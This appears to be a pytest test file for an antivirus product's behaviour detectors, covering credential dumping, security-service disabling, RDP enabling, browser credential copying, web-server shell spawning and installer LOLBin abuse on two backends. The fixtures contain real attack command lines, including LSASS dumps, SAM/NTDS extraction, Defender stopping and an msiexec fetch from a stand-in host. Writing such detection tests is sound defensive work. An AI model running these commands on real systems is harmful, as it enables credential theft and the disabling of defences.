"""0.88.0：6 个高置信/低误报 API 行为链检测器（凭据转储、安全服务停用、RDP 开放、
浏览器数据导出、服务端进程派生脚本宿主、安装器 LOLBin）双后端正负例与对等性回归。
"""
from __future__ import annotations

from typing import Any

import pytest

from dreamav.api_guard import DETECTORS, ApiBehaviorGuard
from dreamav.guard.api_defense import ApiDefenseManager

NEW_DETECTORS = (
    "credential_dump_command_abuse",
    "security_service_command_abuse",
    "remote_access_enable_abuse",
    "browser_data_theft_abuse",
    "webserver_shell_spawn_abuse",
    "installer_lolbin_abuse",
)

PS = r"C:\Windows\System32\WindowsPowerShell\v1.0\powershell.exe"
CMD = r"C:\Windows\System32\cmd.exe"
W3WP = r"C:\Windows\System32\inetsrv\w3wp.exe"
SQLSERVR = (
    r"C:\Program Files\Microsoft SQL Server\MSSQL15.MSSQLSERVER\MSSQL\Binn\sqlservr.exe"
)


def _available_backends() -> list[str]:
    backends = ["python"]
    try:
        guard = ApiBehaviorGuard(backend="rust")
    except Exception:  # noqa: BLE001
        return backends
    assert guard.backend == "rust"
    guard.close()
    backends.append("rust")
    return backends


BACKENDS = _available_backends()


def _proc(image: str, command: str) -> dict[str, Any]:
    return {
        "api": "CreateProcessW",
        "image": image,
        "target_pid": 0,
        "synchronous": True,
        "command_line": command,
    }


def _regset(image: str, path: str, name: str, data: str) -> dict[str, Any]:
    return {
        "api": "RegSetValueExW",
        "image": image,
        "target_pid": 0,
        "synchronous": True,
        "registry_path": path,
        "value_name": name,
        "value_data": data,
    }


# (用例名, 事件, 期望命中的新检测器, 期望严重度)；严重度为 None 表示不应命中该检测器。
_MATRIX: list[tuple[str, dict[str, Any], str, str | None]] = [
    # 1. credential_dump_command_abuse
    ("procdump_ma_critical", _proc(CMD, r"procdump.exe -ma lsass.exe C:\Dumps\lsass.dmp"),
     "credential_dump_command_abuse", "critical"),
    ("procdump_plain_high", _proc(CMD, r"procdump.exe lsass.exe C:\Dumps\lsass.dmp"),
     "credential_dump_command_abuse", "high"),
    ("procdump_notepad_neg", _proc(CMD, r"procdump.exe -ma notepad.exe C:\Dumps\notepad.dmp"),
     "credential_dump_command_abuse", None),
    ("comsvcs_minidump_critical",
     _proc(r"C:\Users\Public\x.exe",
           r"rundll32.exe C:\Windows\System32\comsvcs.dll MiniDump 640 C:\Temp\out.dmp full"),
     "credential_dump_command_abuse", "critical"),
    ("reg_save_sam_high", _proc(CMD, r"reg save HKLM\SAM C:\Dumps\sam.hiv /y"),
     "credential_dump_command_abuse", "high"),
    ("reg_save_security_temp_critical",
     _proc(CMD, r"reg.exe save HKLM\SECURITY C:\Windows\Temp\sec.hiv /y"),
     "credential_dump_command_abuse", "critical"),
    ("ntdsutil_ifm_critical",
     _proc(CMD, r'ntdsutil.exe "ac i ntds" "ifm" "create full C:\Temp\ntds" q q'),
     "credential_dump_command_abuse", "critical"),
    ("esentutl_ntds_high",
     _proc(CMD, r"esentutl.exe /y C:\Windows\NTDS\ntds.dit /d C:\NTDS\ntds.dit"),
     "credential_dump_command_abuse", "high"),
    ("ps_out_minidump_lsass_critical",
     _proc(CMD, PS + r' -NoProfile -Command "Get-Process lsass | Out-Minidump"'),
     "credential_dump_command_abuse", "critical"),
    ("reg_query_sam_neg", _proc(CMD, r"reg query HKLM\SAM"),
     "credential_dump_command_abuse", None),
    ("ps_get_lsass_neg", _proc(CMD, PS + " -NoProfile -Command Get-Process lsass"),
     "credential_dump_command_abuse", None),
    # 2. security_service_command_abuse
    ("ps_stop_windefend_critical",
     _proc(CMD, PS + " -NoProfile -Command Stop-Service -Name WinDefend -Force"),
     "security_service_command_abuse", "critical"),
    ("ps_set_disabled_critical",
     _proc(CMD, PS + " -NoProfile -Command Set-Service -Name WinDefend -StartupType Disabled"),
     "security_service_command_abuse", "critical"),
    ("ps_set_auto_neg",
     _proc(CMD, PS + " -NoProfile -Command Set-Service -Name WinDefend -StartupType Automatic"),
     "security_service_command_abuse", None),
    ("ps_stop_spooler_neg",
     _proc(CMD, PS + " -NoProfile -Command Stop-Service -Name Spooler -Force"),
     "security_service_command_abuse", None),
    ("wmic_stop_windefend_critical",
     _proc(CMD, r'wmic service where name="WinDefend" call StopService'),
     "security_service_command_abuse", "critical"),
    ("sc_stop_sharedaccess_critical",
     _proc(r"C:\Tools\ops.exe", "sc stop sharedaccess"),
     "security_service_command_abuse", "critical"),
    ("sc_query_sharedaccess_neg",
     _proc(r"C:\Tools\ops.exe", "sc query sharedaccess"),
     "security_service_command_abuse", None),
    ("net_stop_eventlog_high", _proc(CMD, "net stop eventlog"),
     "security_service_command_abuse", "high"),
    ("reg_service_start4_critical",
     _proc(CMD, r'reg add "HKLM\SYSTEM\CurrentControlSet\Services\WinDefend" '
               r"/v Start /t REG_DWORD /d 4 /f"),
     "security_service_command_abuse", "critical"),
    ("reg_service_start2_neg",
     _proc(CMD, r'reg add "HKLM\SYSTEM\CurrentControlSet\Services\WinDefend" '
               r"/v Start /t REG_DWORD /d 2 /f"),
     "security_service_command_abuse", None),
    ("taskkill_sysmon_high", _proc(CMD, "taskkill /f /im Sysmon64.exe"),
     "security_service_command_abuse", "high"),
    ("taskkill_notepad_neg", _proc(CMD, "taskkill /f /im notepad.exe"),
     "security_service_command_abuse", None),
    # 3. remote_access_enable_abuse
    ("rdp_registry_high",
     _regset(r"C:\Tools\tool.exe",
             r"HKLM\SYSTEM\CurrentControlSet\Control\Terminal Server",
             "fDenyTSConnections", "0"),
     "remote_access_enable_abuse", "high"),
    ("rdp_registry_public_critical",
     _regset(r"C:\Users\Public\tool.exe",
             r"HKLM\SYSTEM\CurrentControlSet\Control\Terminal Server",
             "fDenyTSConnections", "0"),
     "remote_access_enable_abuse", "critical"),
    ("rdp_registry_one_neg",
     _regset(r"C:\Tools\tool.exe",
             r"HKLM\SYSTEM\CurrentControlSet\Control\Terminal Server",
             "fDenyTSConnections", "1"),
     "remote_access_enable_abuse", None),
    ("rdp_reg_command_high",
     _proc(CMD, r'reg add "HKLM\SYSTEM\CurrentControlSet\Control\Terminal Server" '
               r"/v fDenyTSConnections /t REG_DWORD /d 0 /f"),
     "remote_access_enable_abuse", "high"),
    ("rdp_ps_command_high",
     _proc(CMD, PS + r' -NoProfile -Command Set-ItemProperty -Path '
                r'"HKLM:\SYSTEM\CurrentControlSet\Control\Terminal Server" '
                r"-Name fDenyTSConnections -Value 0"),
     "remote_access_enable_abuse", "high"),
    ("rdp_netsh_rule_high",
     _proc(CMD, "netsh advfirewall firewall add rule name=RDP dir=in action=allow "
               "protocol=TCP localport=3389"),
     "remote_access_enable_abuse", "high"),
    ("netsh_show_neg",
     _proc(CMD, "netsh advfirewall firewall show rule name=all"),
     "remote_access_enable_abuse", None),
    # 4. browser_data_theft_abuse
    ("browser_copy_to_temp_critical",
     _proc(CMD, r'copy "C:\Users\bob\AppData\Local\Google\Chrome\User Data\Default\Login Data" '
               r'"C:\Windows\Temp\ld.db"'),
     "browser_data_theft_abuse", "critical"),
    ("browser_copy_backup_high",
     _proc(CMD, r'copy "C:\Users\bob\AppData\Roaming\Mozilla\Firefox\Profiles\ab.default\logins.json" '
               r'"D:\Backup\logins.json"'),
     "browser_data_theft_abuse", "high"),
    ("browser_archive_critical",
     _proc(CMD, PS + r' -NoProfile -Command Compress-Archive -Path '
                r'"C:\Users\bob\AppData\Local\Microsoft\Edge\User Data\Default\Cookies" '
                r"-DestinationPath C:\Backup\c.zip"),
     "browser_data_theft_abuse", "critical"),
    ("robocopy_profile_neg",
     _proc(CMD, r'robocopy "C:\Users\bob\AppData\Local\Google\Chrome\User Data" '
               r"D:\Backup\Chrome /E"),
     "browser_data_theft_abuse", None),
    ("copy_bookmarks_neg",
     _proc(CMD, r'copy "C:\Users\bob\AppData\Local\Google\Chrome\User Data\Default\Bookmarks" '
               r"D:\Backup\Bookmarks"),
     "browser_data_theft_abuse", None),
    # 5. webserver_shell_spawn_abuse
    ("w3wp_spawn_cmd_critical", _proc(W3WP, "cmd.exe /c whoami"),
     "webserver_shell_spawn_abuse", "critical"),
    ("nginx_spawn_ps_critical",
     _proc(r"C:\nginx\nginx.exe", "powershell.exe -enc SQBFAFgA"),
     "webserver_shell_spawn_abuse", "critical"),
    ("sqlservr_spawn_cmd_high", _proc(SQLSERVR, "cmd.exe /c whoami"),
     "webserver_shell_spawn_abuse", "high"),
    ("sqlservr_spawn_ps_encoded_critical",
     _proc(SQLSERVR, "powershell.exe -nop -enc SQBFAFgA"),
     "webserver_shell_spawn_abuse", "critical"),
    ("w3wp_spawn_notepad_neg", _proc(W3WP, r"notepad.exe C:\Temp\a.txt"),
     "webserver_shell_spawn_abuse", None),
    ("cmd_spawn_cmd_neg", _proc(CMD, "cmd.exe /c whoami"),
     "webserver_shell_spawn_abuse", None),
    # 6. installer_lolbin_abuse
    ("msiexec_url_critical",
     _proc(CMD, "msiexec.exe /i http://evil.example/a.msi /qn"),
     "installer_lolbin_abuse", "critical"),
    ("msiexec_unc_high",
     _proc(CMD, r"msiexec.exe /i \\fileserver\share\a.msi /qn"),
     "installer_lolbin_abuse", "high"),
    ("msiexec_temp_neg",
     _proc(CMD, r'msiexec.exe /i "C:\Users\bob\AppData\Local\Temp\setup.msi" /qn'),
     "installer_lolbin_abuse", None),
    ("msiexec_normal_neg",
     _proc(CMD, r'msiexec.exe /i "C:\Program Files\Vendor\app.msi" /qn'),
     "installer_lolbin_abuse", None),
    ("installutil_public_critical",
     _proc(CMD, r"C:\Windows\Microsoft.NET\Framework64\v4.0.30319\InstallUtil.exe "
               r"C:\Users\Public\a.dll"),
     "installer_lolbin_abuse", "critical"),
    ("installutil_appdata_critical",
     _proc(CMD, r"C:\Windows\Microsoft.NET\Framework64\v4.0.30319\InstallUtil.exe "
               r"C:\Users\bob\AppData\Local\evil.dll"),
     "installer_lolbin_abuse", "critical"),
    ("installutil_project_neg",
     _proc(CMD, r"InstallUtil.exe C:\Projects\App\bin\Debug\App.exe"),
     "installer_lolbin_abuse", None),
]


def _prepared_events() -> list[tuple[str, dict[str, Any], str, str | None]]:
    prepared = []
    for index, (name, event, detector, severity) in enumerate(_MATRIX):
        row = dict(event)
        row["pid"] = 9000 + index * 10
        row["create_time"] = 100 + index
        prepared.append((name, row, detector, severity))
    return prepared


CASES = _prepared_events()


def test_new_detectors_registered_and_counted():
    assert len(DETECTORS) >= 54
    for name in NEW_DETECTORS:
        assert name in DETECTORS
    for backend in BACKENDS:
        guard = ApiBehaviorGuard(backend=backend)
        policy = guard.policy()
        assert all(name in policy["detectors"] for name in NEW_DETECTORS)
        counts = guard.status()["stats"]["detector_counts"]
        assert len(counts) == len(DETECTORS)
        assert all(name in counts for name in NEW_DETECTORS)
        guard.close()


def test_new_detectors_can_be_disabled_individually():
    for backend in BACKENDS:
        guard = ApiBehaviorGuard(backend=backend)
        try:
            remaining = [name for name in DETECTORS if name != "credential_dump_command_abuse"]
            guard.configure({"detectors": remaining})
            assert "credential_dump_command_abuse" not in guard.policy()["detectors"]
            event = _proc(CMD, r"procdump.exe -ma lsass.exe C:\Dumps\lsass.dmp")
            event.update({"pid": 4321, "create_time": 55})
            result = guard.ingest(event, now=10.0)
            assert not [row for row in result["findings"]
                        if row["detector"] == "credential_dump_command_abuse"]
            guard.configure({"detectors": list(DETECTORS)})
            event.update({"pid": 4322, "create_time": 56})
            result = guard.ingest(event, now=11.0)
            assert [row for row in result["findings"]
                    if row["detector"] == "credential_dump_command_abuse"]
        finally:
            guard.close()


@pytest.mark.parametrize("backend", BACKENDS)
def test_detector_matrix_hits_and_negatives(backend: str):
    guard = ApiBehaviorGuard(backend=backend)
    try:
        for name, event, detector, severity in CASES:
            result = guard.ingest(event, now=float(event["create_time"]))
            new_hits = {row["detector"]: row["severity"] for row in result["findings"]
                        if row["detector"] in NEW_DETECTORS}
            if severity is None:
                assert detector not in new_hits, f"{name}: 不应命中 {detector}: {new_hits}"
            else:
                assert new_hits.get(detector) == severity, (
                    f"{name}: 期望 {detector}/{severity}，实际 {new_hits}"
                )
            # 矩阵设计为单检测器命中：不允许同一事件意外触发其他新检测器
            expected = {detector} if severity is not None else set()
            assert set(new_hits) == expected, f"{name}: 意外命中其他新检测器 {new_hits}"
    finally:
        guard.close()


def test_new_detector_titles_and_scores():
    expected = {
        "credential_dump_command_abuse": "凭据转储/窃取命令行",
        "security_service_command_abuse": "安全/防火墙服务被命令停用",
        "remote_access_enable_abuse": "远程桌面（RDP）被开放",
        "browser_data_theft_abuse": "浏览器凭据/会话数据被复制导出",
        "webserver_shell_spawn_abuse": "服务端进程派生脚本宿主命令",
        "installer_lolbin_abuse": "安装器 LOLBin 远程/临时路径执行",
    }
    guard = ApiBehaviorGuard(backend="python")
    try:
        seen: dict[str, tuple[str, float]] = {}
        for name, event, detector, severity in CASES:
            if severity is None:
                continue
            result = guard.ingest(event, now=float(event["create_time"]))
            for row in result["findings"]:
                if row["detector"] == detector:
                    seen.setdefault(detector, (row["title"], float(row["score"])))
        assert set(seen) == set(expected)
        for detector, (title, score) in seen.items():
            assert title == expected[detector]
            assert score in (94.0, 93.0, 86.0, 85.0)
            assert guard.status()["stats"]["detector_counts"][detector] >= 1
    finally:
        guard.close()


def test_python_and_rust_findings_are_equivalent_on_matrix():
    if "rust" not in BACKENDS:
        pytest.skip("Rust 核心不可用")
    py_guard = ApiBehaviorGuard(backend="python")
    rs_guard = ApiBehaviorGuard(backend="rust")
    try:
        for name, event, _, _ in CASES:
            now = float(event["create_time"])
            py_result = py_guard.ingest(dict(event), now=now)
            rs_result = rs_guard.ingest(dict(event), now=now)
            py_rows = [(row["detector"], row["severity"], round(float(row["score"]), 1),
                        row["title"], row["reason"]) for row in py_result["findings"]]
            rs_rows = [(row["detector"], row["severity"], round(float(row["score"]), 1),
                        row["title"], row["reason"]) for row in rs_result["findings"]]
            assert py_rows == rs_rows, f"{name}: Python 与 Rust 结果不一致\n{py_rows}\n{rs_rows}"
            assert py_result["decision"] == rs_result["decision"], name
    finally:
        py_guard.close()
        rs_guard.close()


def test_benign_daily_activity_has_no_new_detector_findings():
    benign = [
        _proc(CMD, PS + " -NoProfile -Command Get-Service -Name WinDefend"),
        _proc(CMD, PS + " -NoProfile -Command Get-MpComputerStatus"),
        _proc(CMD, PS + " -NoProfile -Command Restart-Service -Name Spooler -Force"),
        _proc(CMD, "sc query windefend"),
        _proc(CMD, "net start eventlog"),
        _proc(CMD, r'reg query "HKLM\SYSTEM\CurrentControlSet\Control\Terminal Server" '
                   r"/v fDenyTSConnections"),
        _proc(CMD, "netsh advfirewall firewall show rule name=all"),
        _proc(CMD, r'robocopy "C:\Users\bob\Documents" "D:\Backup\Docs" /E'),
        _proc(CMD, r'copy "C:\Users\bob\AppData\Local\Google\Chrome\User Data\Default\Bookmarks" '
                   r"D:\Backup\Bookmarks"),
        _proc(CMD, r'msiexec.exe /i "C:\Users\bob\AppData\Local\Temp\setup.msi" /qn'),
        _proc(CMD, r"InstallUtil.exe C:\Projects\App\bin\Debug\App.exe"),
        _proc(CMD, r"procdump.exe -ma notepad.exe C:\Dumps\notepad.dmp"),
        _proc(CMD, r"reg save HKCU\Software\Vendor\Settings C:\Dumps\user.hiv /y"),
        _proc(CMD, r"esentutl.exe /y C:\Backup\a.edb /d C:\Backup\b.edb"),
        _proc(r"C:\nginx\nginx.exe", "nginx.exe -s reload"),
        _proc(r"C:\Windows\System32\svchost.exe", "svchost.exe -k netsvcs"),
    ]
    for backend in BACKENDS:
        guard = ApiBehaviorGuard(backend=backend)
        try:
            for index, event in enumerate(benign):
                row = dict(event)
                row["pid"] = 12000 + index
                row["create_time"] = 200 + index
                result = guard.ingest(row, now=float(row["create_time"]))
                hits = [f for f in result["findings"] if f["detector"] in NEW_DETECTORS]
                assert hits == [], f"{backend} 良性事件误报: {event['command_line']} -> {hits}"
        finally:
            guard.close()


def test_manager_block_detectors_accepts_new_detector_names():
    manager = ApiDefenseManager({
        "kernel_guard_enabled": False,
        "builtin_api_rules": False,
        "mode": "protect",
        "block_detectors": ["credential_dump_command_abuse"],
    })
    try:
        event = _proc(CMD, r"procdump.exe -ma lsass.exe C:\Dumps\lsass.dmp")
        event.update({"pid": 14001, "create_time": 300})
        result = manager.ingest_event(event, now=300.0)
        assert result["decision"]["action"] == "block"
        assert result["decision"]["detector"] == "credential_dump_command_abuse"
        benign = _proc(CMD, "ipconfig /all")
        benign.update({"pid": 14002, "create_time": 301})
        benign_result = manager.ingest_event(benign, now=301.0)
        assert benign_result["decision"]["action"] != "block"
    finally:
        manager.close()
